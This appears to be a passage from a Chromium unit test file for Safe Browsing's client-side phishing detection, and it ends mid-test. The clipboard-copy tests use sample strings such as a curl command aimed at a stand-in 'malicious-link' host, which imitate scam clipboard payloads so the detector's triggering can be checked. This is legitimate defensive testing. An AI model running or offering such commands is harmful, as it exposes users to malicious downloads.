// Copyright 2026 The Chromium Authors
// Use of this source code is governed by a BSD-style license that can be
// found in the LICENSE file.

#include "components/safe_browsing/core/browser/client_side_detection/client_side_detection_host_base.h"

#include <memory>
#include <optional>
#include <string>
#include <vector>

#include "base/base_switches.h"
#include "base/functional/callback_helpers.h"
#include "base/memory/weak_ptr.h"
#include "base/metrics/field_trial.h"
#include "base/test/metrics/histogram_tester.h"
#include "base/test/scoped_command_line.h"
#include "base/test/scoped_feature_list.h"
#include "base/test/task_environment.h"
#include "build/build_config.h"
#include "components/content_settings/core/browser/host_content_settings_map.h"
#include "components/history/core/browser/history_service.h"
#include "components/optimization_guide/core/feature_registry/feature_keys.h"
#include "components/optimization_guide/core/model_execution/test/mock_remote_model_executor.h"
#include "components/safe_browsing/core/browser/client_side_detection/client_side_detection_feature_cache_base.h"
#include "components/safe_browsing/core/browser/client_side_detection/client_side_detection_service_base.h"
#include "components/safe_browsing/core/browser/client_side_detection/credit_card_form_event.h"
#include "components/safe_browsing/core/browser/client_side_detection/intelligent_scan_delegate/intelligent_scan_delegate_base.h"
#include "components/safe_browsing/core/browser/db/sb_protocol_manager_util.h"
#include "components/safe_browsing/core/browser/verdict_cache_manager.h"
#include "components/safe_browsing/core/common/features.h"
#include "components/safe_browsing/core/common/phishing_classifier/scorer.h"
#include "components/safe_browsing/core/common/phishing_classifier/test_utils.h"
#include "components/safe_browsing/core/common/proto/csd.pb.h"
#include "components/safe_browsing/core/common/safe_browsing_prefs.h"
#include "components/safe_browsing/core/common/visual_utils.h"
#include "components/sync_preferences/testing_pref_service_syncable.h"
#include "net/http/http_status_code.h"
#include "testing/gmock/include/gmock/gmock.h"
#include "testing/gtest/include/gtest/gtest.h"
#include "third_party/skia/include/core/SkBitmap.h"
#include "ui/gfx/image/image.h"
#include "url/gurl.h"

using ::testing::_;
using ::testing::Mock;
using ::testing::Optional;
using ::testing::Return;

namespace safe_browsing {

class MockClientSideDetectionServiceBase
    : public ClientSideDetectionServiceBase {
 public:
  MockClientSideDetectionServiceBase()
      : ClientSideDetectionServiceBase(
            std::unique_ptr<ClientSideDetectionServiceBase::Delegate>(nullptr),
            nullptr) {}

  MOCK_METHOD(int, GetTriggerModelVersion, (), (const, override));
  MOCK_METHOD(bool, IsModelAvailable, (), (const, override));
  MOCK_METHOD(bool, HasImageEmbeddingModel, (), (const, override));
  MOCK_METHOD(bool,
              IsModelMetadataImageEmbeddingVersionMatching,
              (),
              (const, override));
  MOCK_METHOD(void,
              SendClientReportPhishingRequest,
              (std::unique_ptr<ClientPhishingRequest> verdict,
               ClientReportPhishingRequestCallback callback,
               const std::string& access_token),
              (override));
};

class MockIntelligentScanDelegate : public IntelligentScanDelegate {
 public:
  MOCK_METHOD(bool,
              ShouldRequestIntelligentScan,
              (ClientPhishingRequest*),
              (override));
  MOCK_METHOD(ModelType, GetIntelligentScanModelType, (bool), (override));
  MOCK_METHOD(bool, IsAtIntelligentScanQuota, (), (override));
  MOCK_METHOD(std::optional<base::UnguessableToken>,
              StartIntelligentScan,
              (std::string,
               std::string,
               std::optional<std::string>,
               IntelligentScanDoneCallback),
              (override));
  MOCK_METHOD(bool,
              CancelIntelligentScan,
              (const base::UnguessableToken&),
              (override));
  MOCK_METHOD(bool,
              ShouldShowScamWarning,
              (std::optional<IntelligentScanVerdict>),
              (override));
  MOCK_METHOD(void, OnScamWarningShown, (), (override));
};

gfx::Image CreateTestImage() {
  SkBitmap bitmap;
  bitmap.allocN32Pixels(48, 48);
  bitmap.eraseColor(SK_ColorWHITE);
  return gfx::Image::CreateFrom1xBitmap(bitmap);
}

class TestClientSideDetectionHostBase : public ClientSideDetectionHostBase {
 public:
  TestClientSideDetectionHostBase(
      VerdictCacheManager* cache_manager,
      PrefService* pref_service,
      history::HistoryService* history_service,
      base::WeakPtr<ClientSideDetectionServiceBase> csd_service,
      bool is_off_the_record,
      IntelligentScanDelegate* intelligent_scan_delegate = nullptr)
      : ClientSideDetectionHostBase(csd_service,
                                    cache_manager,
                                    intelligent_scan_delegate,
                                    pref_service,
                                    /*token_fetcher=*/nullptr,
                                    history_service,
                                    is_off_the_record) {}
  ~TestClientSideDetectionHostBase() override = default;

  using ClientSideDetectionHostBase::GetBlockingPageThreatType;

  MOCK_METHOD(void,
              GetInnerText,
              (HostInnerTextCallback callback, InnerTextPurpose purpose),
              (override));

  MOCK_METHOD(std::vector<GURL>, GetRedirectChain, (), (override));
  MOCK_METHOD(bool, IsAccountSignedIn, (), (override));
  MOCK_METHOD(bool, IsErrorDocument, (), (override));
  MOCK_METHOD(ChromeUserPopulation, GetUserPopulation, (), (override));
  MOCK_METHOD(void,
              MaybeStartGeminiAntiscamProtection,
              (GURL url,
               ClientSideDetectionType request_type,
               std::optional<bool> did_match_high_confidence_allowlist),
              (override));
  GURL GetCurrentUrl() const override {
    if (current_url_override_.has_value()) {
      return *current_url_override_;
    }
    return current_url();
  }
  void set_current_url_override(const GURL& url) {
    current_url_override_ = url;
  }
  void clear_current_url_override() { current_url_override_.reset(); }
  MOCK_METHOD(void,
              ClassifyPhishingThroughThresholds,
              (ClientPhishingRequest * verdict),
              (override));
  MOCK_METHOD(void, MaybeRunUserReportCallback, (), (override));

  ClientSideDetectionFeatureCacheBase* GetFeatureCache() override {
    return &feature_cache_;
  }

  void MaybeStartImageEmbedding(
      std::unique_ptr<ClientPhishingRequest> verdict,
      std::optional<bool> did_match_high_confidence_allowlist,
      bool is_invalid_ip,
      PhishingDetectorResult result) override {
    if (use_browser_side_image_embedding_) {
      StartBrowserSideImageEmbedding(std::move(verdict),
                                     did_match_high_confidence_allowlist,
                                     is_invalid_ip, result);
    }
  }

  void CaptureScreenshot(ScreenshotCallback callback) override {
    ++capture_screenshot_count_;
    if (defer_screenshot_) {
      pending_screenshot_callback_ = std::move(callback);
      return;
    }
    std::move(callback).Run(next_screenshot_);
  }

  // Runs the capture callback held back by `set_defer_screenshot(true)`.
  void FinishDeferredScreenshot() {
    ASSERT_TRUE(pending_screenshot_callback_);
    std::move(pending_screenshot_callback_).Run(next_screenshot_);
  }

  visual_utils::CanExtractVisualFeaturesResult
  DetermineVisualFeaturesExtraction() override {
    return can_extract_visual_features_result_;
  }

  void OnVisualClassificationEarlyReturn(
      VisualClassificationEarlyReturnReason reason) override {
    last_early_return_reason_ = reason;
    ClientSideDetectionHostBase::OnVisualClassificationEarlyReturn(reason);
  }

  void CancelPendingRequests() override {
    ++cancel_pending_requests_count_;
    // Mirrors the platform hosts, which cancel the browser-side engines as
    // part of cancelling pending requests.
    CancelBrowserSideClassification();
    ClientSideDetectionHostBase::CancelPendingRequests();
  }

  void set_use_browser_side_image_embedding(bool value) {
    use_browser_side_image_embedding_ = value;
  }
  void set_next_screenshot(const gfx::Image& image) {
    next_screenshot_ = image;
  }
  void set_defer_screenshot(bool value) { defer_screenshot_ = value; }
  void set_can_extract_visual_features_result(
      visual_utils::CanExtractVisualFeaturesResult result) {
    can_extract_visual_features_result_ = result;
  }

  void MaybeStartPreClassification(
      ClientSideDetectionType request_type) override {
    preclassification_count_++;
    last_preclassification_request_type_ = request_type;
    set_last_committed_url(request_type, current_url());
  }

  credit_card_form::ReferringApp GetReferringApp() const override {
    return referring_app_;
  }

  void set_referring_app(credit_card_form::ReferringApp referring_app) {
    referring_app_ = referring_app;
  }

  MOCK_METHOD(void,
              MaybeShowPhishingWarning,
              (bool is_from_cache,
               ClientSideDetectionType request_type,
               std::optional<ClientSideDetectionType> cached_request_type,
               std::optional<bool> did_match_high_confidence_allowlist,
               GURL phishing_url,
               bool is_phishing,
               std::optional<net::HttpStatusCode> response_code,
               std::optional<IntelligentScanVerdict> intelligent_scan_verdict),
              (override));

  void CallMaybeShowPhishingWarning(
      bool is_from_cache,
      ClientSideDetectionType request_type,
      std::optional<bool> did_match_high_confidence_allowlist,
      GURL phishing_url,
      bool is_phishing,
      std::optional<net::HttpStatusCode> response_code,
      std::optional<IntelligentScanVerdict> intelligent_scan_verdict,
      std::optional<ClientSideDetectionType> cached_request_type =
          std::nullopt) {
    ClientSideDetectionHostBase::MaybeShowPhishingWarning(
        is_from_cache, request_type, cached_request_type,
        did_match_high_confidence_allowlist, phishing_url, is_phishing,
        response_code, intelligent_scan_verdict);
  }

  std::optional<double> GetSiteEngagementScore(const GURL& url) const override {
    return site_engagement_score_;
  }

  void set_site_engagement_score(std::optional<double> score) {
    site_engagement_score_ = score;
  }

  std::string GetPageTitle() const override { return page_title_; }

  void set_page_title(std::string page_title) {
    page_title_ = std::move(page_title);
  }

  MOCK_METHOD(void,
              ShowBlockingPage,
              (GURL phishing_url,
               ClientSideDetectionType request_type,
               std::optional<ClientSideDetectionType> cached_request_type,
               std::optional<IntelligentScanVerdict> intelligent_scan_verdict,
               bool is_phishing,
               bool should_show_scam_warning),
              (override));
  MOCK_METHOD(void,
              UpdateDebuggingMetadataWithNetworkResult,
              (GURL phishing_url, net::HttpStatusCode response_code),
              (override));

  void AddReferrerChain(ClientPhishingRequest* verdict) override {}

  using ClientSideDetectionHostBase::
      AddMiscellaneousMetadataToClientPhishingRequest;
  using ClientSideDetectionHostBase::CancelBrowserSideClassification;
  using ClientSideDetectionHostBase::CancelPendingRequests;
  using ClientSideDetectionHostBase::CanGetAccessToken;
  using ClientSideDetectionHostBase::CanSendSamplePing;
  using ClientSideDetectionHostBase::classification_image_;
  using ClientSideDetectionHostBase::classifier_;
  using ClientSideDetectionHostBase::current_url;
  using ClientSideDetectionHostBase::ExtractClipboardData;
  using ClientSideDetectionHostBase::GetTierValue;
  using ClientSideDetectionHostBase::HasDonePreclassificationCheckOnSameURL;
  using ClientSideDetectionHostBase::HasForceRequestFromRtUrlLookup;
  using ClientSideDetectionHostBase::image_embedder_;
  using ClientSideDetectionHostBase::is_checking_uniform_image;
  using ClientSideDetectionHostBase::is_classifying;
  using ClientSideDetectionHostBase::is_csd_running;
  using ClientSideDetectionHostBase::is_uniform_image_retry_timer_running;
  using ClientSideDetectionHostBase::MaybeSendClientPhishingRequest;
  using ClientSideDetectionHostBase::MaybeStartIntelligentScanForScamDetection;
  using ClientSideDetectionHostBase::NewRequestTypeTierHigher;
  using ClientSideDetectionHostBase::OnCreditCardFormVisitCount;
  using ClientSideDetectionHostBase::OnImageEmbeddingDone;
  using ClientSideDetectionHostBase::OnInnerTextComplete;
  using ClientSideDetectionHostBase::OnIntelligentScanDone;
  using ClientSideDetectionHostBase::OnTextCopiedToClipboard;
  using ClientSideDetectionHostBase::OnVisualClassificationDone;
  using ClientSideDetectionHostBase::PhishingDetectionDone;
  using ClientSideDetectionHostBase::PhishingImageEmbeddingDone;
  using ClientSideDetectionHostBase::SendRequest;
  using ClientSideDetectionHostBase::set_current_url;
  using ClientSideDetectionHostBase::set_is_classifying;
  using ClientSideDetectionHostBase::set_is_csd_running;
  using ClientSideDetectionHostBase::set_last_request_type;
  using ClientSideDetectionHostBase::ShouldAcceptHCAllowlist;
  using ClientSideDetectionHostBase::ShouldCaptureScreenshotForIntelligentScan;
  using ClientSideDetectionHostBase::StartBrowserSideImageEmbedding;
  using ClientSideDetectionHostBase::StartIntelligentScan;
  using ClientSideDetectionHostBase::StartVisualClassification;

  ClientSideDetectionFeatureCacheBase feature_cache_;
  std::optional<ClientSideDetectionType> last_preclassification_request_type_;
  credit_card_form::ReferringApp referring_app_ =
      credit_card_form::ReferringApp::kNoReferringApp;
  std::optional<double> site_engagement_score_;
  std::optional<GURL> current_url_override_;
  std::string page_title_;
  bool use_browser_side_image_embedding_ = false;
  gfx::Image next_screenshot_;
  bool defer_screenshot_ = false;
  ScreenshotCallback pending_screenshot_callback_;
  int capture_screenshot_count_ = 0;
  int cancel_pending_requests_count_ = 0;
  visual_utils::CanExtractVisualFeaturesResult
      can_extract_visual_features_result_ = visual_utils::
          CanExtractVisualFeaturesResult::kCanExtractVisualFeatures;
  std::optional<VisualClassificationEarlyReturnReason>
      last_early_return_reason_;
  int preclassification_count_ = 0;
};

class ClientSideDetectionHostBaseTest : public testing::Test {
 protected:
  ClientSideDetectionHostBaseTest() = default;
  ~ClientSideDetectionHostBaseTest() override = default;

  void SetUp() override {
    RegisterProfilePrefs(prefs_.registry());
    HostContentSettingsMap::RegisterProfilePrefs(prefs_.registry());
    content_setting_map_ = new HostContentSettingsMap(
        &prefs_, false /* is_off_the_record */, false /* store_last_modified */,
        false /* restore_session */, false /* should_record_metrics */);
    cache_manager_ = std::make_unique<VerdictCacheManager>(
        /*history_service=*/nullptr, content_setting_map_.get(), &prefs_,
        /*sync_observer=*/nullptr);

    host_ = std::make_unique<TestClientSideDetectionHostBase>(
        cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
        /*csd_service=*/nullptr, /*is_off_the_record=*/false);
  }

  void TearDown() override {
    host_.reset();
    cache_manager_->Shutdown();
    cache_manager_.reset();
    content_setting_map_->ShutdownOnUIThread();
  }

  base::test::TaskEnvironment task_environment_{
      base::test::TaskEnvironment::TimeSource::MOCK_TIME};
  sync_preferences::TestingPrefServiceSyncable prefs_;
  scoped_refptr<HostContentSettingsMap> content_setting_map_;
  std::unique_ptr<VerdictCacheManager> cache_manager_;
  std::unique_ptr<TestClientSideDetectionHostBase> host_;
  base::test::ScopedFeatureList feature_list_;
};

TEST(ClientSideDetectionHostBaseStaticTest, GetBlockingPageThreatType) {
  EXPECT_EQ(TestClientSideDetectionHostBase::GetBlockingPageThreatType(
                /*is_phishing=*/true, ThreatSubtype::UNKNOWN),
            SBThreatType::SB_THREAT_TYPE_URL_CLIENT_SIDE_PHISHING);
  EXPECT_EQ(TestClientSideDetectionHostBase::GetBlockingPageThreatType(
                /*is_phishing=*/false,
                ThreatSubtype::SCAM_EXPERIMENT_CATCH_ALL_ENFORCEMENT),
            SBThreatType::SB_THREAT_TYPE_URL_CLIENT_SIDE_PHISHING);
  EXPECT_EQ(TestClientSideDetectionHostBase::GetBlockingPageThreatType(
                /*is_phishing=*/false,
                ThreatSubtype::SCAM_EXPERIMENT_VERDICT_BILLING),
            SBThreatType::SB_THREAT_TYPE_BILLING);
  // The phishing interstitial takes precedence over the billing interstitial.
  EXPECT_EQ(
      TestClientSideDetectionHostBase::GetBlockingPageThreatType(
          /*is_phishing=*/true, ThreatSubtype::SCAM_EXPERIMENT_VERDICT_BILLING),
      SBThreatType::SB_THREAT_TYPE_URL_CLIENT_SIDE_PHISHING);
}

TEST_F(ClientSideDetectionHostBaseTest, PriorityTier) {
  // Lower tier value means higher priority tier.
  EXPECT_EQ(host_->GetTierValue(NOTIFICATION_PERMISSION_PROMPT), 0);
  EXPECT_EQ(host_->GetTierValue(FORCE_REQUEST), 1);
  EXPECT_EQ(host_->GetTierValue(KEYBOARD_LOCK_REQUESTED), 1);
  EXPECT_EQ(host_->GetTierValue(USER_REPORT), 1);
  EXPECT_EQ(host_->GetTierValue(VIBRATION_API), 2);
  EXPECT_EQ(host_->GetTierValue(CLIPBOARD_COPY_API), 2);
  EXPECT_EQ(host_->GetTierValue(CREDIT_CARD_FORM), 2);
  EXPECT_EQ(host_->GetTierValue(UNFAMILIAR_LOGIN_PAGE), 2);
  EXPECT_EQ(host_->GetTierValue(TRIGGER_MODELS), 3);
  EXPECT_EQ(host_->GetTierValue(IMAGE_EMBEDDING_MATCH), 3);

  EXPECT_DEATH_IF_SUPPORTED(
      host_->GetTierValue(CLIENT_SIDE_DETECTION_TYPE_UNSPECIFIED), "");
  EXPECT_DEATH_IF_SUPPORTED(host_->GetTierValue(POINTER_LOCK_REQUESTED), "");
  EXPECT_DEATH_IF_SUPPORTED(host_->GetTierValue(FULLSCREEN_API), "");
  EXPECT_DEATH_IF_SUPPORTED(host_->GetTierValue(POLICY_ENGINE), "");

  // Default last request type is unspecified, so any new request type is
  // higher.
  EXPECT_TRUE(host_->NewRequestTypeTierHigher(TRIGGER_MODELS));

  // Simulate last request being TRIGGER_MODELS (tier 3):
  host_->set_last_request_type(TRIGGER_MODELS);
  // IMAGE_EMBEDDING_MATCH is also tier 3, so it is not higher (returns false).
  EXPECT_FALSE(host_->NewRequestTypeTierHigher(IMAGE_EMBEDDING_MATCH));
  // KEYBOARD_LOCK_REQUESTED is tier 1 (higher than tier 3), so returns true.
  EXPECT_TRUE(host_->NewRequestTypeTierHigher(KEYBOARD_LOCK_REQUESTED));
}

TEST_F(ClientSideDetectionHostBaseTest,
       HasDonePreclassificationCheckOnSameURL) {
  GURL url1("https://example.com/1");
  GURL url2("https://example.com/2");

  host_->set_current_url(url1);
  // If last_committed_url_map_ doesn't have TRIGGER_MODELS entry, it should
  // return false.
  EXPECT_FALSE(host_->HasDonePreclassificationCheckOnSameURL(TRIGGER_MODELS));

  // Simulating check completed on url1.
  host_->MaybeStartPreClassification(TRIGGER_MODELS);
  EXPECT_TRUE(host_->HasDonePreclassificationCheckOnSameURL(TRIGGER_MODELS));

  // Navigating to url2.
  host_->set_current_url(url2);
  EXPECT_FALSE(host_->HasDonePreclassificationCheckOnSameURL(TRIGGER_MODELS));
}

TEST_F(ClientSideDetectionHostBaseTest, HasForceRequestFromRtUrlLookup) {
  GURL url("https://example.com/");
  host_->set_current_url(url);

  // Enhanced protection is disabled by default.
  SetEnhancedProtectionPrefForTests(&prefs_, false);
  EXPECT_FALSE(host_->HasForceRequestFromRtUrlLookup());

  // Enable Enhanced Protection.
  SetEnhancedProtectionPrefForTests(&prefs_, true);

  // Cache manager has no verdict.
  EXPECT_FALSE(host_->HasForceRequestFromRtUrlLookup());

  // Set cached verdict to FORCE_REQUEST.
  RTLookupResponse response;
  RTLookupResponse::ThreatInfo* threat_info = response.add_threat_info();
  threat_info->set_verdict_type(RTLookupResponse::ThreatInfo::DANGEROUS);
  threat_info->set_threat_type(
      RTLookupResponse::ThreatInfo::SOCIAL_ENGINEERING);
  threat_info->set_cache_duration_sec(60);
  threat_info->set_cache_expression_using_match_type("example.com/");
  threat_info->set_cache_expression_match_type(
      RTLookupResponse::ThreatInfo::EXACT_MATCH);
  response.set_client_side_detection_type(FORCE_REQUEST);
  cache_manager_->CacheRealTimeUrlVerdict(response, base::Time::Now());

  EXPECT_TRUE(host_->HasForceRequestFromRtUrlLookup());
}

TEST_F(ClientSideDetectionHostBaseTest,
       HasForceRequestFromRtUrlLookupRedirectChain) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndDisableFeature(
      kClientSideDetectionRedirectChainKillswitch);

  GURL url1("https://example.com/1");
  GURL url2("https://example.com/2");
  host_->set_current_url(url2);

  SetEnhancedProtectionPrefForTests(&prefs_, true);

  // Redirect chain has url1 and url2.
  std::vector<GURL> redirect_chain = {url1, url2};
  EXPECT_CALL(*host_, GetRedirectChain())
      .WillRepeatedly(Return(redirect_chain));

  // Cache has no entries.
  EXPECT_FALSE(host_->HasForceRequestFromRtUrlLookup());

  // Set cached verdict for redirect source url1 to FORCE_REQUEST.
  RTLookupResponse response;
  RTLookupResponse::ThreatInfo* threat_info = response.add_threat_info();
  threat_info->set_verdict_type(RTLookupResponse::ThreatInfo::DANGEROUS);
  threat_info->set_threat_type(
      RTLookupResponse::ThreatInfo::SOCIAL_ENGINEERING);
  threat_info->set_cache_duration_sec(60);
  threat_info->set_cache_expression_using_match_type("example.com/1");
  threat_info->set_cache_expression_match_type(
      RTLookupResponse::ThreatInfo::EXACT_MATCH);
  response.set_client_side_detection_type(FORCE_REQUEST);
  cache_manager_->CacheRealTimeUrlVerdict(response, base::Time::Now());

  // Should identify FORCE_REQUEST in redirect chain.
  EXPECT_TRUE(host_->HasForceRequestFromRtUrlLookup());

  // Enable redirect chain killswitch.
  base::test::ScopedFeatureList killswitch_feature_list;
  killswitch_feature_list.InitAndEnableFeature(
      kClientSideDetectionRedirectChainKillswitch);

  // With killswitch enabled, it should return false (ignore redirect chain
  // FORCE_REQUEST).
  EXPECT_FALSE(host_->HasForceRequestFromRtUrlLookup());
}

TEST_F(ClientSideDetectionHostBaseTest, OnTextCopiedToClipboard) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionClipboardCopyApi,
      {{"MinLength", "10"}, {"MaxLength", "1000"}});

  // Enhanced Protection is disabled.
  SetEnhancedProtectionPrefForTests(&prefs_, false);
  host_->last_preclassification_request_type_.reset();
  host_->OnTextCopiedToClipboard(u"http://malicious-link.com/payload");

  // Verify that StartPreClassification is NOT called.
  EXPECT_FALSE(host_->last_preclassification_request_type_.has_value());

  // Enable Enhanced Protection.
  SetEnhancedProtectionPrefForTests(&prefs_, true);

  // Too short payload (length 8 < 10).
  host_->OnTextCopiedToClipboard(u"curl abc");
  EXPECT_FALSE(host_->last_preclassification_request_type_.has_value());

  // Too long payload (length 2005 > 1000).
  std::u16string long_payload = u"curl " + std::u16string(2000, 'a');
  host_->OnTextCopiedToClipboard(long_payload);
  EXPECT_FALSE(host_->last_preclassification_request_type_.has_value());

  // Valid payload. `MaybeStartPreClassification()` should be triggered.
  host_->OnTextCopiedToClipboard(
      u"curl http://malicious-link-valid-length-payload.com/");
  ASSERT_TRUE(host_->last_preclassification_request_type_.has_value());
  EXPECT_EQ(host_->last_preclassification_request_type_, CLIPBOARD_COPY_API);
}

TEST_F(ClientSideDetectionHostBaseTest,
       OnTextCopiedToClipboard_NegativeLengthParamsUseDefaults) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionClipboardCopyApi,
      {{"MinLength", "-1"}, {"MaxLength", "-1"}});

  SetEnhancedProtectionPrefForTests(&prefs_, true);

  // Too short payload (length 8 < default 10).
  host_->last_preclassification_request_type_.reset();
  host_->OnTextCopiedToClipboard(u"curl abc");
  EXPECT_FALSE(host_->last_preclassification_request_type_.has_value());

  // Too long payload (length 2005 > default 1000).
  std::u16string long_payload = u"curl " + std::u16string(2000, 'a');
  host_->OnTextCopiedToClipboard(long_payload);
  EXPECT_FALSE(host_->last_preclassification_request_type_.has_value());

  // Valid payload. Negative MinLength should fall back to default rather than
  // wrapping to SIZE_MAX.
  host_->OnTextCopiedToClipboard(
      u"curl http://malicious-link-valid-length-payload.com/");
  ASSERT_TRUE(host_->last_preclassification_request_type_.has_value());
  EXPECT_EQ(host_->last_preclassification_request_type_, CLIPBOARD_COPY_API);
}

TEST_F(ClientSideDetectionHostBaseTest,
       AddMiscellaneousMetadataToClientPhishingRequest) {
  base::test::ScopedFeatureList isolated_trials;
  isolated_trials.InitWithEmptyFeatureAndFieldTrialLists();

  base::FieldTrialList::CreateFieldTrial("ClientSideDetectionTestTrial",
                                         "Enabled_20261130");
  base::FieldTrialList::CreateFieldTrial("SafeBrowsingTestTrial", "Control");
  base::FieldTrialList::CreateFieldTrial("SafeBrowsingDedupTrial", "Enabled");
  base::FieldTrialList::CreateFieldTrial("ExternalStudyForCsdFeature",
                                         "Enabled");
  base::FieldTrialList::CreateFieldTrial("UnrelatedTrial", "Enabled");
  base::FieldTrialList::CreateFieldTrial("ClientSideDetectionInactiveTrial",
                                         "Enabled");
  base::FieldTrialList::CreateFieldTrial("ClientSideDetectionLaunchTrial",
                                         "EnabledLaunch");
  base::FieldTrialList::CreateFieldTrial("ClientSideDetectionControlLaunch",
                                         "ControlLaunch");
  base::FieldTrialList::CreateFieldTrial("ClientSideDetectionPreperiodTrial",
                                         "Preperiod_Enabled");
  base::FieldTrialList::CreateFieldTrial("ClientSideDetectionDefaultTrial",
                                         "Default");
#if !BUILDFLAG(IS_IOS)
  base::FieldTrialList::CreateFieldTrial(
      "ClientSideDetectionSecondForceRequestWithDelay", "Enabled");
#endif
  base::FieldTrialList::CreateFieldTrial(
      "ClientSideDetectionKeyboardLockUniformPageDelay", "Enabled_500ms");

  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitFromCommandLine(
      "ClientSideDetectionExternalFeature<ExternalStudyForCsdFeature.Enabled,"
#if !BUILDFLAG(IS_IOS)
      "ClientSideDetectionSecondForceRequestWithDelay<"
      "ClientSideDetectionSecondForceRequestWithDelay.Enabled,"
#endif
      "ClientSideDetectionKeyboardLockUniformPageDelay<"
      "ClientSideDetectionKeyboardLockUniformPageDelay.Enabled_500ms",
      "");

  for (const char* trial :
       {"ClientSideDetectionTestTrial", "SafeBrowsingTestTrial",
        "SafeBrowsingDedupTrial", "ExternalStudyForCsdFeature",
        "UnrelatedTrial", "ClientSideDetectionLaunchTrial",
        "ClientSideDetectionControlLaunch", "ClientSideDetectionPreperiodTrial",
        "ClientSideDetectionDefaultTrial",
#if !BUILDFLAG(IS_IOS)
        "ClientSideDetectionSecondForceRequestWithDelay",
#endif
        "ClientSideDetectionKeyboardLockUniformPageDelay"}) {
    base::FieldTrialList::FindFullName(trial);
  }

  GURL url("https://example.com/some-page");
  host_->set_current_url(url);
  host_->set_last_request_type(TRIGGER_MODELS);

  ChromeUserPopulation population;
  population.set_user_population(ChromeUserPopulation::ENHANCED_PROTECTION);
  population.add_finch_active_groups("SafeBrowsingDedupTrial.Enabled");
  EXPECT_CALL(*host_, GetUserPopulation()).WillRepeatedly(Return(population));

  ClientPhishingRequest request;
  request.set_url(url.spec());
  request.set_client_side_detection_type(TRIGGER_MODELS);

  host_->AddMiscellaneousMetadataToClientPhishingRequest(
      &request, /*is_invalid_ip=*/false);

  EXPECT_EQ(request.url(), url.spec());
  EXPECT_EQ(request.client_side_detection_type(), TRIGGER_MODELS);
  EXPECT_EQ(request.population().user_population(),
            ChromeUserPopulation::ENHANCED_PROTECTION);
  EXPECT_THAT(
      request.population().finch_active_groups(),
      ::testing::ElementsAre("SafeBrowsingDedupTrial.Enabled",
                             "ClientSideDetectionTestTrial.Enabled_20261130",
                             "ExternalStudyForCsdFeature.Enabled",
                             "SafeBrowsingTestTrial.Control"));
}

TEST_F(ClientSideDetectionHostBaseTest, PhishingDetectionDoneMetricsAndCache) {
  GURL url("https://example.com/");
  host_->set_current_url(url);

  SetEnhancedProtectionPrefForTests(&prefs_, true);

  MockClientSideDetectionServiceBase mock_csd_service;
  EXPECT_CALL(mock_csd_service, GetTriggerModelVersion())
      .WillRepeatedly(Return(12345));

  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url);

  base::HistogramTester histograms;
  base::TimeTicks start_time = base::TimeTicks::Now();

  ClientPhishingRequest request;
  request.set_url(url.spec());
  request.set_client_score(0.9f);

  host_->PhishingDetectionDone(
      TRIGGER_MODELS, /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false, /*is_invalid_ip=*/false,
      start_time, PhishingDetectorResult::CLASSIFICATION_SUCCESS, request);

  // Histograms should be logged.
  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingDetectorResult.TriggerModel",
      PhishingDetectorResult::CLASSIFICATION_SUCCESS, 1);

  // Verify Cache has correct model version.
  auto* metadata =
      host_->feature_cache_.GetOrCreateDebuggingMetadataForURL(url);
  ASSERT_NE(metadata, nullptr);
  EXPECT_EQ(metadata->csd_model_version(), 12345);
  EXPECT_EQ(metadata->phishing_detector_result(),
            PhishingDetectorResult::CLASSIFICATION_SUCCESS);
}

TEST_F(ClientSideDetectionHostBaseTest,
       PhishingDetectionDoneFailedClassification) {
  base::HistogramTester histograms;
  base::TimeTicks start_time = base::TimeTicks::Now();

  // Set internal state to true to verify it is reset.
  host_->set_is_csd_running(true);
  host_->set_is_classifying(true);

  // Failed detector result.
  host_->PhishingDetectionDone(TRIGGER_MODELS, /*is_sample_ping=*/false,
                               /*did_match_high_confidence_allowlist=*/false,
                               /*is_invalid_ip=*/false, start_time,
                               PhishingDetectorResult::CLASSIFIER_NOT_READY,
                               std::nullopt);

  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingDetectorResult.TriggerModel",
      PhishingDetectorResult::CLASSIFIER_NOT_READY, 1);

  // Verify state transitions.
  EXPECT_FALSE(host_->is_csd_running());
  EXPECT_FALSE(host_->is_classifying());
}

TEST_F(ClientSideDetectionHostBaseTest, SendRequest) {
  GURL url("https://example.com/");
  host_->set_current_url(url);

  MockClientSideDetectionServiceBase mock_csd_service;
  // Recreate host with injected mock service
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url);

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_score(0.9f);
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  // Verify that Gemini Antiscam protection is potentially started.
  EXPECT_CALL(*host_,
              MaybeStartGeminiAntiscamProtection(url, TRIGGER_MODELS, _))
      .Times(1);

  // Verify that the request is forwarded to the service.
  EXPECT_CALL(mock_csd_service, SendClientReportPhishingRequest(_, _, "token"))
      .WillOnce(
          [](std::unique_ptr<ClientPhishingRequest> verdict,
             ClientSideDetectionServiceBase::ClientReportPhishingRequestCallback
                 callback,
             const std::string& access_token) {
            std::move(callback).Run(GURL("https://example.com/"), true,
                                    net::HTTP_OK, std::nullopt);
          });

  EXPECT_CALL(*host_,
              MaybeShowPhishingWarning(
                  /*is_from_cache=*/false,
                  /*request_type=*/TRIGGER_MODELS,
                  /*cached_request_type=*/testing::Eq(std::nullopt),
                  /*did_match_high_confidence_allowlist=*/Optional(false),
                  /*phishing_url=*/GURL("https://example.com/"),
                  /*is_phishing=*/true,
                  /*response_code=*/Optional(net::HTTP_OK),
                  /*intelligent_scan_verdict=*/_))
      .Times(1);

  host_->SendRequest(std::move(verdict), "token",
                     /*did_match_high_confidence_allowlist=*/false,
                     /*is_invalid_ip=*/false);

  // State should be reset.
